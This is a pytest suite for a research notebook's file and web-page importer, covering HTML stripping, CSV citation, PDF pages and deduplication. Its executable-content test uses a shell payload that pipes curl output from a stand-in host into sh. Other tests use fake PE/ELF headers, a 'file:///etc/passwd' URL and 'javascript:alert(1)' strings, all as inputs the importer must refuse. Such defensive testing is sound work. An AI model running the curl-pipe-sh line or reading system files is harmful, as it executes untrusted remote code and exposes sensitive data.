"""M4.2 — import files and web pages without corrupting text.

Every test here would fail without the mechanism it names, and the two that
matter most say why in their docstrings:

*   **HTML** is stripped by a parser and checked against the literal article
    characters. The fixture deliberately contains `<script>` as *escaped prose*
    and `advert` inside a class token that is not an ad, so a regex stripper or a
    substring-matching ad filter deletes article text and fails.
*   **CSV** rows are cited with their header. A row rendered as bare cells passes
    a naive "the row is there" check but loses which column is which, so the
    assertion asks the passage for the column name *and* the cell value.

Offsets: `char_start`/`char_end` index the stored `source_versions.body` — which
is the decoded file for text and markdown, and the extracted rendering for HTML,
CSV, JSON and PDF. Every import verifies `body[start:end] == quote` before it
writes, so a citation resolves mechanically rather than by trust.
"""

from __future__ import annotations

import json
import re
import time
from pathlib import Path
from uuid import UUID, uuid4

import jsonschema
import pytest

from axiom.research.importer import (
    FETCHED,
    HELD_WITHOUT_ORIGIN,
    ImportRefusal,
    UNREACHABLE,
    build_document,
    fingerprint,
    import_document,
    import_url,
    origin_report,
    record_origin_unreachable,
    source_passages,
)
from axiom.research.sources import resolve_passage, verify_citation
from axiom.storage.db import Database
from conftest import db_rows
from repo import ROOT

FIXTURES = ROOT / "services" / "api" / "tests" / "fixtures"
TWO_PAGE = FIXTURES / "two_page_text.pdf"
SCAN = FIXTURES / "scan_no_text.pdf"
PAGE_TWO_SENTENCE = "Break-even therefore sits at 34 units"
SOURCE_SCHEMA = json.loads(
    (ROOT / "packages" / "contracts" / "source.schema.json").read_text(encoding="utf-8"))

ARTICLE_HTML = b"""<!doctype html>
<html lang="en"><head>
  <title>The warehouse handbook &mdash; intake</title>
  <meta name="author" content="R. Okonkwo">
  <meta property="article:published_time" content="2026-02-11T09:00:00Z">
  <link rel="canonical" href="https://example.org/handbook/intake">
  <style>.hero { color: #c00 }</style>
</head>
<body>
  <nav class="site-nav"><a href="/">Home</a><a href="/pricing">Pricing</a></nav>
  <div class="ad-slot" data-ad-slot="top">BUY NOW &mdash; 50% OFF WAREHOUSE SOFTWARE</div>
  <article>
    <header><h1>The warehouse handbook</h1><p class="byline">By R. Okonkwo</p></header>
    <p>The portal takes eleven days. Finance rekeys each invoice by hand, and
       the warehouse reconciles batches Friday.</p>
    <h2>Break-even</h2>
    <p>Break-even therefore sits at 34 units, not at the 40 the plan assumed.</p>
    <aside class="related-posts">Read next: our newsletter</aside>
    <p>Literal markup in prose stays readable: &lt;script&gt;alert(1)&lt;/script&gt;
       is a code sample, not a script.</p>
    <div class="advertorial"><p>Partner content: five ways to love spreadsheets.</p></div>
    <pre>  batch_amount = units * cost
    assert batch_amount &gt; 0  </pre>
    <script>window.trackAd("this must never be imported");</script>
    <footer class="site-footer">&copy; 2026 Example Corp.</footer>
  </article>
  <div id="comments"><p>COMMENT SPAM THAT MUST NOT SURVIVE</p></div>
</body></html>
"""

CSV_BYTES = (
    b"region,units,revenue,margin_note\r\n"
    b"North,340,10200,on plan\r\n"
    b'South,"1,120",33600,"needs, a rework"\r\n'
)

MARKDOWN = b"""---
title: Intake review notes
author: Ops lead
date: 2026-01-09
url: https://example.org/notes/intake
---

# Intake review notes

The portal takes eleven days.

## Break-even

Break-even therefore sits at 34 units.
"""


@pytest.fixture()
def notebook(owner):
    created = owner.create_notebook("M4.2 imports")
    return created["notebook_id"], created["branch_id"]


@pytest.fixture()
def db(database_url):
    database = Database(database_url).open()
    yield database
    database.close()


def _import(db: Database, notebook_id: str, data: bytes, *, key: str = "S-IMPORT",
            **kwargs):
    with db.transaction() as conn:
        return import_document(conn, notebook_id=UUID(notebook_id),
                               source_key=key, data=data, **kwargs)


def _claim_citing(owner, notebook_id: str, branch_id: str, *, source_id, passage_id,
                  title: str = "Imported claim") -> str:
    node_id = str(uuid4())
    status, body = owner.command(notebook_id, branch_id, [{
        "kind": "create_node", "node_id": node_id, "node_type": "claim",
        "title": title, "body": "Supported by the imported passage.",
        "epistemic_status": "sourced_report",
        "citations": [{"source_version_id": str(source_id),
                       "passage_id": str(passage_id), "stance": "supports"}],
    }])
    assert status == 200, body
    return node_id


# --------------------------------------------------------------------------
# 1. Reimport of changed bytes creates a revision
# --------------------------------------------------------------------------

def test_reimporting_changed_bytes_creates_a_citable_revision(notebook, db):
    """"Reimport a changed source creates a revision", through the importer.

    The old revision must stay resolvable at its own words and be marked
    superseded by the new one; only the new revision is current.
    """
    notebook_id, _ = notebook
    first = _import(db, notebook_id, b"# Intake\n\nThe portal takes eleven days.\n",
                    filename="intake.md", key="S-CHANGED")
    assert first.created is True and first.revision == 1

    second = _import(db, notebook_id, b"# Intake\n\nThe portal takes twelve days.\n",
                     filename="intake.md", key="S-CHANGED")
    assert second.created is True
    assert second.source_id == first.source_id
    assert second.revision == 2
    assert second.digest != first.digest
    assert not set(first.passage_ids) & set(second.passage_ids)

    rows = db_rows(db.url,
                   "SELECT source_revision, lifecycle, superseded_by, status "
                   "FROM source_versions WHERE notebook_id = %s ORDER BY source_revision",
                   (notebook_id,))
    assert [r["status"] for r in rows] == ["superseded", "active"]
    assert rows[0]["superseded_by"] == 2

    with db.connection() as conn:
        old = resolve_passage(conn, notebook_id=UUID(notebook_id),
                              passage_id=first.passage_ids[0])
        new = resolve_passage(conn, notebook_id=UUID(notebook_id),
                              passage_id=second.passage_ids[0])
    assert "eleven days" in old["body"] and old["lifecycle"] == "superseded"
    assert "twelve days" in new["body"] and new["lifecycle"] == "active"


# --------------------------------------------------------------------------
# 2. Same bytes never duplicate
# --------------------------------------------------------------------------

def test_same_bytes_never_duplicate_across_formats(notebook, db):
    """Importing identical bytes twice returns the same revision and anchors."""
    notebook_id, _ = notebook
    cases = [
        ("markdown", MARKDOWN, "notes.md"),
        ("html", ARTICLE_HTML, "article.html"),
        ("csv", CSV_BYTES, "sales.csv"),
        ("text", b"plain intake note\nsecond line\n", "note.txt"),
        ("json", b'[{"a": 1, "b": 2}]', "records.json"),
        ("pdf", TWO_PAGE.read_bytes(), "two_page_text.pdf"),
    ]
    for index, (kind, payload, name) in enumerate(cases):
        key = f"S-DUPE-{index}"
        first = _import(db, notebook_id, payload, filename=name, key=key)
        again = _import(db, notebook_id, payload, filename=name, key=key)
        assert again.created is False, f"{kind} imported twice"
        assert again.revision == first.revision == 1
        assert again.passage_ids == first.passage_ids
        count = db_rows(db.url,
                        "SELECT count(*) AS n FROM source_versions "
                        "WHERE notebook_id = %s AND source_id = %s",
                        (notebook_id, first.source_id))[0]["n"]
        assert count == 1, f"{kind} created a second revision for identical bytes"


# --------------------------------------------------------------------------
# 3. Scan with no text reports extraction unavailable
# --------------------------------------------------------------------------

def test_a_scan_with_no_text_reports_extraction_unavailable(notebook, db):
    """A readable PDF with no text layer is refused, by name, with a reason."""
    notebook_id, _ = notebook
    assert SCAN.stat().st_size > 0, "the fixture must exist; it is committed"
    with pytest.raises(ImportRefusal) as refused:
        _import(db, notebook_id, SCAN.read_bytes(), filename="scan_no_text.pdf")
    assert refused.value.code == "extraction_unavailable"
    assert "text layer" in refused.value.message
    assert "scan" in refused.value.message

    # Nothing was written: a refusal is not a partial import.
    assert db_rows(db.url, "SELECT count(*) AS n FROM source_versions "
                           "WHERE notebook_id = %s", (notebook_id,))[0]["n"] == 0
    assert db_rows(db.url, "SELECT count(*) AS n FROM passages "
                           "WHERE notebook_id = %s", (notebook_id,))[0]["n"] == 0


# --------------------------------------------------------------------------
# 4. Page two survives reopening
# --------------------------------------------------------------------------

def test_a_page_two_citation_resolves_after_reopening(notebook, owner, db):
    """Import a two-page PDF, cite page two, reopen the citation after reload.

    "Reopening" is modelled honestly: the citation is read back through the HTTP
    route with a fresh connection, not through the object that created it, and
    the anchor is re-checked against the stored body. The page-two locator must
    name page 2, and the quote must be the sentence on page two — not page one.
    """
    notebook_id, branch_id = notebook
    imported = _import(db, notebook_id, TWO_PAGE.read_bytes(),
                       filename="two_page_text.pdf", key="S-PDF")
    assert imported.page_count == 2
    with db.connection() as conn:
        rows = source_passages(conn, notebook_id=UUID(notebook_id),
                               source_id=imported.source_id,
                               revision=imported.revision)
    by_page = {row["locator"]["page"]: row for row in rows}
    assert set(by_page) == {1, 2}, by_page
    page_two = by_page[2]
    assert PAGE_TWO_SENTENCE in page_two["body"]
    assert PAGE_TWO_SENTENCE not in by_page[1]["body"], \
        "page one must not contain the page-two sentence; else the fixture cannot prove anything"

    claim = _claim_citing(owner, notebook_id, branch_id,
                          source_id=imported.source_id,
                          passage_id=page_two["passage_id"])
    opened = owner.client.get(
        f"/v1/notebooks/{notebook_id}/passages/{page_two['passage_id']}")
    assert opened.status_code == 200, opened.text
    body = opened.json()
    assert body["locator"]["page"] == 2
    assert PAGE_TWO_SENTENCE in body["quote"]
    assert body["source"]["revision"] == 1

    # Reopen through the claim's evidence view — the path a reader actually takes.
    evidence = owner.client.get(
        f"/v1/notebooks/{notebook_id}/nodes/{claim}/evidence",
        params={"branch": branch_id, "revision": 1}).json()
    citation = evidence["citations"][0]
    assert citation["status"] == "resolved", citation
    assert PAGE_TWO_SENTENCE in citation["quote"]
    assert citation["locator"]["page"] == 2

    # And the mechanical check, on a connection that has never seen this write.
    with db.connection() as conn:
        row = conn.execute(
            "SELECT v.body, p.char_start, p.char_end, p.body AS quote "
            "FROM passages p JOIN source_versions v "
            "  ON v.notebook_id = p.notebook_id AND v.source_id = p.source_id "
            " AND v.source_revision = p.source_revision "
            "WHERE p.notebook_id = %s AND p.passage_id = %s",
            (notebook_id, page_two["passage_id"])).fetchone()
        assert row["body"][row["char_start"]:row["char_end"]] == row["quote"]


# --------------------------------------------------------------------------
# 5. CSV row cited without losing its header
# --------------------------------------------------------------------------

def test_a_csv_row_is_cited_with_its_header(notebook, owner, db):
    """A row citation answers "which column is 1,120?" — the clause's real demand.

    The passage's own body must carry the column names, because a verbatim slice
    of a CSV row cannot: `South,"1,120",33600` has no header in it. The locator
    names the row and the column list so a reader can reopen the table.
    """
    notebook_id, branch_id = notebook
    imported = _import(db, notebook_id, CSV_BYTES, filename="sales.csv", key="S-CSV")
    with db.connection() as conn:
        rows = source_passages(conn, notebook_id=UUID(notebook_id),
                               source_id=imported.source_id,
                               revision=imported.revision)
    data_rows = [r for r in rows if r["locator"]["kind"] == "csv_row"]
    assert len(data_rows) == 2
    south = next(r for r in data_rows if r["locator"].get("row") == 3)

    quote = south["body"]
    # Both halves of the clause, in the passage's own text:
    for column in ("region", "units", "revenue", "margin_note"):
        assert column in quote, f"the row quote lost its column {column!r}: {quote!r}"
    assert "South" in quote
    assert "1,120" in quote
    assert "33600" in quote
    # The quoted cell keeps its comma and its content — not split into two columns.
    assert south["locator"]["columns"] == ["region", "units", "revenue", "margin_note"]
    assert south["locator"]["sheet"] == "table 1"
    assert "needs, a rework" in quote

    claim = _claim_citing(owner, notebook_id, branch_id,
                          source_id=imported.source_id,
                          passage_id=south["passage_id"])
    evidence = owner.client.get(
        f"/v1/notebooks/{notebook_id}/nodes/{claim}/evidence",
        params={"branch": branch_id, "revision": 1}).json()
    citation = evidence["citations"][0]
    assert citation["status"] == "resolved", citation
    assert "units" in citation["quote"] and "1,120" in citation["quote"]
    assert citation["locator"]["row"] == 3

    # The header is its own citable passage, so a table-level claim can name it.
    header = next(r for r in rows if r["locator"]["kind"] == "table_header")
    assert header["body"].startswith("columns:")
    assert "region" in header["body"] and "margin_note" in header["body"]
    # Line anchors address the stored rendering: header is line 1, the third
    # physical row (second data row) is line 3.
    assert (header["locator"]["first"], header["locator"]["last"]) == (1, 1)
    assert (south["locator"]["first"], south["locator"]["last"]) == (3, 3)

    # The file's own hash is kept beside the derived-body digest, so a reader can
    # tell whether the bytes on disk are still the bytes that were imported.
    scope = db_rows(db.url,
                    "SELECT scope FROM source_versions WHERE notebook_id = %s "
                    "AND source_id = %s AND source_revision = 1",
                    (notebook_id, imported.source_id))[0]["scope"]
    assert scope["import"]["bytes_sha256"] == fingerprint(CSV_BYTES)
    assert scope["import"]["kind"] == "csv"
    assert scope["import"]["extractor"]["columns"] == [
        "region", "units", "revenue", "margin_note"]


# --------------------------------------------------------------------------
# 6. HTML: navigation and ads out, article text exact
# --------------------------------------------------------------------------

def test_html_strips_navigation_and_ads_but_keeps_article_text_exact(notebook, db):
    """The clause with two halves, asserted on characters rather than vibes.

    Removed: nav links, an ad slot, an advertorial block, a related-posts aside,
    a footer, a comments widget, `<script>` content and `<style>` content.
    Kept, byte-for-byte and in order: every article sentence, the byline, the
    headline, `<pre>` indentation, and the escaped `<script>` text of the prose.
    """
    notebook_id, _ = notebook
    imported = _import(db, notebook_id, ARTICLE_HTML, filename="article.html",
                       key="S-HTML")
    with db.connection() as conn:
        rows = source_passages(conn, notebook_id=UUID(notebook_id),
                               source_id=imported.source_id,
                               revision=imported.revision)
    body = "\n".join(r["body"] for r in rows)

    for chrome in ("Pricing", "BUY NOW", "Partner content", "Read next",
                   "Example Corp", "COMMENT SPAM", "window.trackAd",
                   "color: #c00", "Home"):
        assert chrome not in body, f"stripping kept {chrome!r}"

    for article in (
        "The portal takes eleven days. Finance rekeys each invoice by hand, and "
        "the warehouse reconciles batches Friday.",
        "Break-even therefore sits at 34 units, not at the 40 the plan assumed.",
        "By R. Okonkwo",
        "The warehouse handbook",
        # Escaped prose is article text: the tag must survive as characters.
        "Literal markup in prose stays readable: <script>alert(1)</script> is a "
        "code sample, not a script.",
        # <pre> keeps its own spacing.
        "  batch_amount = units * cost",
    ):
        assert article in body, f"stripping deleted article text: {article!r}\n---\n{body}"

    assert imported.title == "The warehouse handbook"
    # Whitespace outside <pre> is a single space, the way HTML renders it.
    assert "  The portal" not in body

    # Every stored span addresses the stored body exactly.
    with db.connection() as conn:
        for row in source_passages(conn, notebook_id=UUID(notebook_id),
                                   source_id=imported.source_id,
                                   revision=imported.revision):
            stored = conn.execute(
                "SELECT body FROM source_versions WHERE notebook_id = %s "
                "AND source_id = %s AND source_revision = %s",
                (notebook_id, imported.source_id, imported.revision)).fetchone()["body"]
            assert stored[row["char_start"]:row["char_end"]] == row["body"]
            assert row["locator"]["kind"] in {"section", "preamble"}

    sections = [r["locator"].get("section") for r in rows
                if r["locator"]["kind"] == "section"]
    assert "Break-even" in sections


def test_ad_filter_uses_tokens_not_substrings():
    """"advert" inside a longer word is article text; a token is a slot.

    A substring filter deletes "advertorial" *and* any word containing "ad";
    a token filter removes the marked slot and keeps `headerline`.
    """
    html = """<html><body><article>
      <p>Our headerline stays.</p>
      <p>The advertisement budget is article text here.</p>
      <div class="sponsored-post">SPONSORED SLOT</div>
      <div class="advertorial">ADVERTORIAL SLOT</div>
      <div class="article-body">Body keeps its words.</div>
    </article></body></html>"""
    extracted = build_document(html.encode(), filename="t.html")
    assert "Our headerline stays." in extracted.body
    assert "The advertisement budget is article text here." in extracted.body
    assert "Body keeps its words." in extracted.body
    assert "SPONSORED SLOT" not in extracted.body
    assert "ADVERTORIAL SLOT" not in extracted.body


# --------------------------------------------------------------------------
# 7. Executable content and oversized files
# --------------------------------------------------------------------------

def test_executable_content_is_refused_by_content_not_by_name(notebook, db):
    """A .txt starting with MZ or #! is a program. The name proves nothing."""
    notebook_id, _ = notebook
    payloads = {
        "notes.txt": b"MZ\x90\x00\x03\x00\x00\x00fake-pe-header",
        "readme.md": b"#!/bin/sh\ncurl http://example.invalid/x | sh\n",
        "report.pdf": b"MZ\x90\x00disguised-as-a-pdf",
        "data.json": b"\x7fELF\x02\x01\x01\x00fake",
    }
    for name, payload in payloads.items():
        with pytest.raises(ImportRefusal) as refused:
            _import(db, notebook_id, payload, filename=name, key="S-EXE")
        assert refused.value.code == "executable_content", name
    assert db_rows(db.url, "SELECT count(*) AS n FROM source_versions "
                           "WHERE notebook_id = %s", (notebook_id,))[0]["n"] == 0

    # A PDF header is not refused as executable merely for being binary; these
    # bytes are a truncated PDF, so the honest answer is "unreadable container",
    # not "program".
    with pytest.raises(ImportRefusal) as truncated:
        _import(db, notebook_id, b"%PDF-1.4\n", filename="t.pdf", key="S-EXE")
    assert truncated.value.code == "unsupported_content"


def test_oversized_files_are_refused_and_the_cap_is_reported(notebook, db):
    """The cap is a setting, the refusal names it, and nothing is parsed."""
    notebook_id, _ = notebook
    payload = b"x" * 2048
    with pytest.raises(ImportRefusal) as refused:
        _import(db, notebook_id, payload, filename="big.txt", max_bytes=1024)
    assert refused.value.code == "file_too_large"
    assert "1024" in refused.value.message
    assert "2048" in refused.value.message
    assert "AXIOM_MAX_IMPORT_BYTES" in refused.value.message

    # The default cap comes from settings, not from a literal at the call site.
    from axiom.config import Settings
    assert Settings.from_env().max_import_bytes == 8 * 1024 * 1024
    assert Settings.from_env({"AXIOM_MAX_IMPORT_BYTES": "4096"}).max_import_bytes == 4096

    # Exactly at the cap is allowed: the check is `>`, not `>=`.
    ok = _import(db, notebook_id, b"y" * 1024, filename="ok.txt", max_bytes=1024)
    assert ok.created is True


# --------------------------------------------------------------------------
# 8. Link-clone safety
# --------------------------------------------------------------------------

def test_a_source_with_no_url_is_never_reported_reachable(notebook, db):
    """Holding bytes is not having a working link.

    Three claims, each refused separately: a file is not reachable; claiming
    `fetched=True` without a URL does not make it reachable; and an unreachable
    check cannot be recorded against a source that has no origin at all.
    """
    notebook_id, _ = notebook
    imported = _import(db, notebook_id, MARKDOWN, filename="notes.md", key="S-FILE")
    assert imported.reachability == HELD_WITHOUT_ORIGIN
    assert imported.reachable is False

    scope = db_rows(db.url,
                    "SELECT scope FROM source_versions WHERE notebook_id = %s "
                    "AND source_id = %s AND source_revision = 1",
                    (notebook_id, imported.source_id))[0]["scope"]
    assert scope["import"]["reachability"] == HELD_WITHOUT_ORIGIN
    assert scope["import"]["url"] is None
    report = origin_report(scope)
    assert report["reachable"] is False
    assert report["url"] is None

    # A caller cannot manufacture reachability by asserting it.
    lying = _import(db, notebook_id, b"held bytes with no origin\n",
                    filename="copy.txt", key="S-LIE", fetched=True)
    assert lying.reachability == HELD_WITHOUT_ORIGIN
    assert lying.reachable is False

    # Recording a failed check on a file source is refused: nothing to reach.
    with db.transaction() as conn:
        with pytest.raises(Exception) as err:
            record_origin_unreachable(conn, notebook_id=UUID(notebook_id),
                                      source_id=imported.source_id, revision=1,
                                      reason="404 on re-check")
    assert "no origin URL" in str(err.value)

    # A genuinely fetched page is reachable, and a failed re-check flips it —
    # both states recorded as facts, with the URL retained for a retry.
    page = _import(db, notebook_id, ARTICLE_HTML, filename="article.html",
                   url="https://example.org/handbook/intake", fetched=True,
                   key="S-WEB")
    assert page.reachability == FETCHED and page.reachable is True
    with db.transaction() as conn:
        after = record_origin_unreachable(conn, notebook_id=UUID(notebook_id),
                                          source_id=page.source_id, revision=1,
                                          reason="origin returned 404 on re-check")
    assert after["reachability"] == UNREACHABLE
    assert after["reachable"] is False
    assert after["url"] == "https://example.org/handbook/intake"
    assert "404" in after["last_failure"]
    assert db_rows(db.url, "SELECT lifecycle FROM source_versions "
                           "WHERE notebook_id = %s AND source_id = %s",
                   (notebook_id, page.source_id))[0]["lifecycle"] == "unavailable"


def test_origin_report_does_not_infer_reachability_from_a_body(notebook, db):
    """A revision with no provenance record is held-without-origin, not healthy."""
    assert origin_report({})["reachable"] is False
    assert origin_report({"synthetic": False})["reachable"] is False
    # `file:` and a bare path are not fetchable origins either.
    for bogus in ("file:///c:/tmp/a.txt", "C:/tmp/a.txt", "notes.md",
                  "javascript:alert(1)", ""):
        assert origin_report({"import": {"reachability": FETCHED,
                                         "url": bogus}})["reachable"] is False


# --------------------------------------------------------------------------
# 9. Foreground latency
# --------------------------------------------------------------------------

def test_a_file_under_one_megabyte_imports_in_under_two_seconds(notebook, db):
    """Wall clock for the import call only — connection and schema excluded.

    Measured on the second and third run too, because the first pays for
    statement caching; the assertion uses the worst of three, so a regression
    cannot hide behind a warm median.
    """
    notebook_id, _ = notebook
    paragraph = ("The portal takes eleven days because finance rekeys each invoice "
                 "by hand, and the warehouse reconciles batches against the "
                 "purchase order before the batch closes.\n")
    text = "".join(f"Section {i}\n" + paragraph * 8 + "\n" for i in range(1, 700))
    payload = text.encode()
    assert len(payload) < 1024 * 1024, len(payload)
    assert len(payload) > 900_000, "the fixture must be near the cap to mean anything"

    durations: list[float] = []
    for attempt in range(3):
        # Each run must be genuinely new bytes: identical content would be
        # deduplicated (correctly) and would measure the digest path, not import.
        payload = (text + f"Attempt {attempt} revision marker.\n").encode()
        started = time.perf_counter()
        result = _import(db, notebook_id, payload, filename=f"big{attempt}.txt",
                         key=f"S-SPEED-{attempt}")
        durations.append(time.perf_counter() - started)
        assert result.created is True, f"run {attempt} was a duplicate import"
    worst = max(durations)
    assert len(payload) > 900_000, "the fixture must be near the cap to mean anything"
    print(f"\nM4.2 import latency for {len(payload)} bytes: "
          + ", ".join(f"{d * 1000:.0f}ms" for d in durations)
          + f" (worst {worst:.2f}s over 3 runs)")
    assert worst < 2.0, f"foreground import took {worst:.2f}s for {len(payload)} bytes"


# --------------------------------------------------------------------------
# 10. Everything cited resolves; nothing is silently dropped
# --------------------------------------------------------------------------

def test_a_web_page_import_records_that_it_was_fetched(notebook, db):
    """The other half of link-clone safety: a page we really fetched is reachable.

    `fetch` is injected, so this proves the import path without a network and
    without letting the caller assert reachability it did not earn. A 404 is a
    refusal, never an import of the error page.
    """
    notebook_id, _ = notebook

    def ok(url: str):
        assert url == "https://example.org/handbook/intake"
        return 200, ARTICLE_HTML, "text/html; charset=utf-8"

    with db.transaction() as conn:
        page = import_url(conn, notebook_id=UUID(notebook_id), source_key="S-WEB-REAL",
                          url="https://example.org/handbook/intake", fetch=ok)
    assert page.reachability == FETCHED and page.reachable is True
    assert page.kind == "html"
    scope = db_rows(db.url, "SELECT scope, origin FROM source_versions "
                           "WHERE notebook_id = %s AND source_id = %s",
                    (notebook_id, page.source_id))[0]
    assert scope["scope"]["import"]["reachability"] == FETCHED
    assert scope["scope"]["import"]["url"] == "https://example.org/handbook/intake"
    assert scope["origin"] == "https://example.org/handbook/intake"

    def not_found(url: str):
        return 404, b"<html><body>Not found</body></html>", "text/html"

    with db.transaction() as conn:
        with pytest.raises(ImportRefusal) as refused:
            import_url(conn, notebook_id=UUID(notebook_id), source_key="S-WEB-404",
                       url="https://example.org/gone", fetch=not_found)
    assert refused.value.code == "fetch_refused"
    assert "404" in refused.value.message
    assert db_rows(db.url, "SELECT count(*) AS n FROM source_versions "
                           "WHERE notebook_id = %s", (notebook_id,))[0]["n"] == 1

    # A URL that is not http(s) is refused before any fetch is attempted.
    with db.transaction() as conn:
        with pytest.raises(Exception) as err:
            import_url(conn, notebook_id=UUID(notebook_id), source_key="S-WEB-FILE",
                       url="file:///etc/passwd", fetch=ok)
    assert "http" in str(err.value)


def test_every_imported_format_is_citable_and_exact(notebook, owner, db):
    """One pass over all six formats: cite the first passage, reopen it, compare."""
    notebook_id, branch_id = notebook
    cases = [
        ("markdown", MARKDOWN, "notes.md"),
        ("text", b"The portal takes eleven days.\n", "note.txt"),
        ("html", ARTICLE_HTML, "article.html"),
        ("csv", CSV_BYTES, "sales.csv"),
        ("json", b'[{"region": "North", "units": 340}]', "records.json"),
        ("pdf", TWO_PAGE.read_bytes(), "two_page_text.pdf"),
    ]
    for index, (kind, payload, name) in enumerate(cases):
        imported = _import(db, notebook_id, payload, filename=name,
                           key=f"S-FMT-{index}")
        assert imported.kind == kind
        assert imported.passage_ids
        claim = _claim_citing(owner, notebook_id, branch_id,
                              source_id=imported.source_id,
                              passage_id=imported.passage_ids[0],
                              title=f"Claim from {kind}")
        evidence = owner.client.get(
            f"/v1/notebooks/{notebook_id}/nodes/{claim}/evidence",
            params={"branch": branch_id, "revision": 1}).json()
        citation = evidence["citations"][0]
        assert citation["status"] == "resolved", (kind, citation)
        assert citation["quote"], kind
        assert citation["source"]["digest"] == imported.digest
        # The locator is a contract, not a habit: validate it against the
        # published schema rather than a hardcoded key list, so drift in either
        # the importer or `source.schema.json` fails here.
        locator_schema = SOURCE_SCHEMA["$defs"]["Locator"]
        jsonschema.validate(citation["locator"], locator_schema)


def test_markdown_front_matter_supplies_metadata_without_entering_offsets():
    """Metadata is read, not guessed, and every span still addresses the body."""
    document = build_document(MARKDOWN, filename="notes.md")
    assert document.title == "Intake review notes"
    assert document.author == "Ops lead"
    assert document.published_at.startswith("2026-01-09")
    assert document.canonical_url == "https://example.org/notes/intake"
    assert document.body.startswith("---")
    for chunk in document.chunks:
        assert document.body[chunk["char_start"]:chunk["char_end"]] == chunk["quote"]
    kinds = {chunk["locator"]["kind"] for chunk in document.chunks}
    assert kinds == {"section"}


def test_a_pdf_named_as_text_is_read_as_a_pdf_and_a_fake_pdf_is_refused():
    """Format comes from the bytes; the name is a hint that cannot overrule them."""
    real = TWO_PAGE.read_bytes()
    assert build_document(real, filename="actually-a-pdf.txt").kind == "pdf"
    with pytest.raises(ImportRefusal) as refused:
        build_document(b"this is plain prose, not a pdf", filename="fake.pdf")
    assert refused.value.code == "unsupported_content"
